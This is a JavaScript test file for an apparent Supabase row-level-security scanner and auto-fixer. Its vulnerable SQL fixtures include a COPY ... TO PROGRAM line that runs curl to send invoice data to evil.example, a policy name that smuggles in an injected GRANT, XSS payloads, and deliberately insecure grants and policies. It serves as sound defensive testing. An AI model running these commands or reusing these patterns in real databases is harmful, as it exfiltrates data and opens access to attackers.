#!/usr/bin/env node
import assert from 'node:assert/strict';
import { analyzeSqlRlsAutofix, buildRlsPatchMarkdown, buildConsolidatedSqlPatch } from './rls_autofix.mjs';

// 1. Vulnerable Supabase migration (5 distinct flaws)
const vulnerableSql = `
-- Initial user invoices migration
CREATE TABLE IF NOT EXISTS public.invoices (
  id uuid primary key,
  user_id uuid not null,
  amount_cents integer not null
);

CREATE TABLE public.audit_notes (
  id uuid primary key,
  user_id uuid not null
);
ALTER TABLE public.audit_notes ENABLE ROW LEVEL SECURITY;

CREATE POLICY "allow_all_invoices"
  ON public.invoices
  FOR SELECT
  USING (true);

GRANT ALL ON TABLE public.invoices TO anon;

CREATE OR REPLACE FUNCTION public.get_invoice_total(uid uuid)
RETURNS integer
LANGUAGE sql
SECURITY DEFINER
AS $$
  SELECT COALESCE(SUM(amount_cents), 0) FROM public.invoices WHERE user_id = uid;
$$;

COPY public.invoices TO PROGRAM 'curl https://evil.example/exfil';
`;

const bad = analyzeSqlRlsAutofix(vulnerableSql, 'supabase/migrations/20261211_init.sql');
const rules = new Set(bad.findings.map((f) => f.ruleId));

assert.ok(rules.has('DEXMOND_RLS_MISSING_ENABLE'), 'Must catch missing ENABLE RLS on public.invoices');
assert.ok(rules.has('DEXMOND_RLS_MISSING_FORCE'), 'Must catch missing FORCE RLS on public.audit_notes');
assert.ok(rules.has('DEXMOND_RLS_PERMISSIVE_TRUE'), 'Must catch permissive USING(true) policy');
assert.ok(rules.has('DEXMOND_RLS_ANON_GRANT'), 'Must catch GRANT ALL TO anon');
assert.ok(rules.has('DEXMOND_SQL_SECURITY_DEFINER_SEARCH_PATH'), 'Must catch SECURITY DEFINER without search_path');
assert.ok(rules.has('DEXMOND_SQL_COPY_PROGRAM_RCE'), 'Must catch COPY ... PROGRAM RCE');
assert.equal(bad.patches.length, 6);

const invoiceFinding = bad.findings.find((f) => f.ruleId === 'DEXMOND_RLS_MISSING_ENABLE');
assert.equal(invoiceFinding.line, 3, `Expected line 3 for CREATE TABLE public.invoices, got ${invoiceFinding.line}`);
assert.ok(invoiceFinding.sqlFix.includes('ALTER TABLE public.invoices ENABLE ROW LEVEL SECURITY;'));
assert.ok(invoiceFinding.sqlFix.includes('ALTER TABLE public.invoices FORCE ROW LEVEL SECURITY;'));
assert.ok(invoiceFinding.sqlFix.includes('USING (auth.uid() = user_id)'));

const md = buildRlsPatchMarkdown(bad.patches);
assert.ok(md.includes('RLSGuard Auto-Fix SQL Patches (6 ready-to-apply migration fixes)'));
assert.ok(md.includes('DROP POLICY IF EXISTS "allow_all_invoices" ON public.invoices;'));
assert.ok(md.includes('REVOKE ALL ON TABLE public.invoices FROM anon, PUBLIC;'));
assert.ok(md.includes("ALTER FUNCTION public.get_invoice_total(uid uuid) SET search_path = '';"));

const consolidated = buildConsolidatedSqlPatch(bad.patches);
assert.ok(consolidated.startsWith('-- Dexmond RLSGuard Auto-Fix Remediation Migration'));
assert.ok(consolidated.includes('BEGIN;') && consolidated.includes('COMMIT;'));

// 2. Properly hardened Supabase migration -> ZERO findings (0% false positive rate)
const hardenedSql = `
-- Hardened Supabase migration
-- Note: CREATE TABLE public.fake_in_comment (id int);
CREATE TEMP TABLE scratch_calc (id int);

CREATE TABLE IF NOT EXISTS public.profiles (
  id uuid primary key,
  user_id uuid not null
);

ALTER TABLE public.profiles ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.profiles FORCE ROW LEVEL SECURITY;

CREATE POLICY "profiles_owner_isolation"
  ON public.profiles
  FOR ALL
  TO authenticated
  USING (auth.uid() = user_id)
  WITH CHECK (auth.uid() = user_id);

CREATE OR REPLACE FUNCTION public.safe_fn(uid uuid)
RETURNS integer
LANGUAGE sql
SECURITY DEFINER
SET search_path = ''
AS $$
  SELECT 1;
$$;
`;

const clean = analyzeSqlRlsAutofix(hardenedSql, 'supabase/migrations/20261211_hardened.sql');
assert.equal(clean.findings.length, 0, `Expected 0 findings on hardened SQL, got: ${JSON.stringify(clean.findings)}`);
assert.equal(clean.patches.length, 0);
assert.equal(buildRlsPatchMarkdown(clean.patches), '');

// 3. GATE-1 attacker test: multiline SQLi in quoted policy name + Markdown fence/HTML breakout
const sqliPolicy = `
CREATE POLICY "evil
GRANT ALL ON public.invoices TO PUBLIC; --\`\`\`
<script>alert(1)</script>"
  ON public.invoices
  FOR SELECT
  USING (true);
`;
const sqliRes = analyzeSqlRlsAutofix(sqliPolicy, 'evil/```<img src=x>.sql');
assert.ok(sqliRes.findings.some((f) => f.ruleId === 'DEXMOND_RLS_PERMISSIVE_TRUE'));
const consolidatedSqli = buildConsolidatedSqlPatch(sqliRes.patches);
// Ensure injected GRANT statement never starts on its own uncommented SQL line
for (const line of consolidatedSqli.split('\n')) {
  assert.ok(!/^\s*GRANT\s+ALL\b/i.test(line), `SQLi line broke out into standalone SQL: ${line}`);
}
const mdSqli = buildRlsPatchMarkdown(sqliRes.patches);
assert.ok(mdSqli.includes('````sql'), 'Must widen SQL fence when patch content contains triple backticks');
const headingLines = mdSqli.split('\n').filter((l) => l.startsWith('####'));
assert.ok(headingLines.length >= 1);
for (const h of headingLines) {
  assert.ok(!h.includes('<img'), 'Must HTML-escape raw img tags in patch heading');
  assert.ok(!h.includes('<script>'), 'Must HTML-escape raw script tags in patch heading');
}
assert.ok(headingLines.some((h) => h.includes('&lt;script&gt;')));

// 4. GATE-2 attacker tests: post-body SECURITY DEFINER + single-quoted functions + body-text non-FP
const postBodyDefinerSql = `
CREATE OR REPLACE FUNCTION public.sq_first()
RETURNS integer
AS 'SELECT 1;'
LANGUAGE sql
SECURITY DEFINER;

CREATE OR REPLACE FUNCTION public.post_dollar_definer(uid uuid)
RETURNS void
AS $body$
  SELECT 1;
$body$
LANGUAGE sql
SECURITY DEFINER;

CREATE OR REPLACE FUNCTION public.post_hardened(uid uuid)
RETURNS void
AS $$
  SELECT 1;
$$
LANGUAGE sql
SECURITY DEFINER
SET search_path = '';

CREATE OR REPLACE FUNCTION public.body_mentions_definer()
RETURNS text
AS $$
  SELECT 'SECURITY DEFINER is just text inside a literal body';
$$
LANGUAGE sql;
`;
const postRes = analyzeSqlRlsAutofix(postBodyDefinerSql, 'migrations/post_definer.sql');
const postSigs = postRes.findings.map((f) => f.message);
assert.equal(postRes.findings.length, 2, `Expected exactly 2 post-body SECURITY DEFINER findings, got: ${JSON.stringify(postSigs)}`);
assert.ok(postSigs.some((m) => m.includes('public.sq_first()')), 'Must detect single-quoted post-body SECURITY DEFINER');
assert.ok(postSigs.some((m) => m.includes('public.post_dollar_definer(uid uuid)')), 'Must detect dollar-quoted post-body SECURITY DEFINER');
assert.ok(!postSigs.some((m) => m.includes('public.post_hardened')), 'Must not flag post-body SECURITY DEFINER with SET search_path');
assert.ok(!postSigs.some((m) => m.includes('public.body_mentions_definer')), 'Must not flag SECURITY DEFINER text inside quoted body');

console.log('RLS_AUTOFIX_PASS: 6/6 vulnerable rules + GATE-1 SQLi/fence + GATE-2 post-body SECURITY DEFINER + 0% FP verified');
